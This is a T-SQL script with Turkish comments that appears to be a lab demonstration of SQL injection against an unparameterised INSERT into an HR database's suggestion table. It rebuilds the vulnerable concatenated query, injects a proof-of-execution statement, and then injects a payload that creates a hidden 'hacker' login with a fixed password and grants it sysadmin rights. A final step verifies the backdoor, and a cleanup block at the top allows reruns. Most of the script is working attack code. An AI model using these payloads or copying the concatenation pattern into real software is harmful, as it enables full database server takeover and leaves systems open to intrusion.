-- ============================================================
-- SQL INJECTION SALDIRISI (zafiyetli, parametresiz sorgu)
-- Uygulamanin kurdugu sorgu birebir yeniden kurulup payload enjekte edilir.
-- Tekrar calistirilabilsin diye basta eski backdoor temizlenir.
-- ============================================================
IF SUSER_ID('hacker') IS NOT NULL
BEGIN
  IF IS_SRVROLEMEMBER('sysadmin','hacker') = 1 ALTER SERVER ROLE sysadmin DROP MEMBER hacker;
  DROP LOGIN hacker;
END
GO
USE HR;
GO
SET NOCOUNT ON;

PRINT '--- 1) NORMAL kayit (parametresiz sorgu) ---';
DECLARE @Ad VARCHAR(200) = 'Ahmet', @Oneri VARCHAR(MAX) = 'Guzel uygulama';
DECLARE @sql NVARCHAR(MAX) =
  N'INSERT INTO dbo.SUGGESTION (NAMESURNAME,DATE_,SUGGESTIONTEXT) VALUES (''' + @Ad + ''',GETDATE(),''' + @Oneri + ''');';
EXEC (@sql);

PRINT '--- 2) INJECTION: Oneri alanina komut enjekte edildi ---';
SET @Oneri = 'test'') SELECT 31337; --';
SET @sql =
  N'INSERT INTO dbo.SUGGESTION (NAMESURNAME,DATE_,SUGGESTIONTEXT) VALUES (''' + @Ad + ''',GETDATE(),''' + @Oneri + ''');';
PRINT 'Olusan SORGU:';
PRINT @sql;
EXEC (@sql);   -- ekrana 31337 doner = enjekte edilen keyfi komut calisti
PRINT '(Yukarida 31337 goruyorsan injection basarili.)';

PRINT '--- 3) P2 BACKDOOR: gizli sysadmin login acildi ---';
SET @Oneri = 'y''); CREATE LOGIN hacker WITH PASSWORD=''Parola123!''; EXEC sp_addsrvrolemember ''hacker'',''sysadmin''; --';
SET @sql =
  N'INSERT INTO dbo.SUGGESTION (NAMESURNAME,DATE_,SUGGESTIONTEXT) VALUES (''' + @Ad + ''',GETDATE(),''' + @Oneri + ''');';
EXEC (@sql);

PRINT '--- 4) DOGRULAMA: hacker sysadmin mi? ---';
SELECT name, type_desc, IS_SRVROLEMEMBER('sysadmin', name) AS sysadmin_mi
FROM sys.server_principals WHERE name = 'hacker';
GO
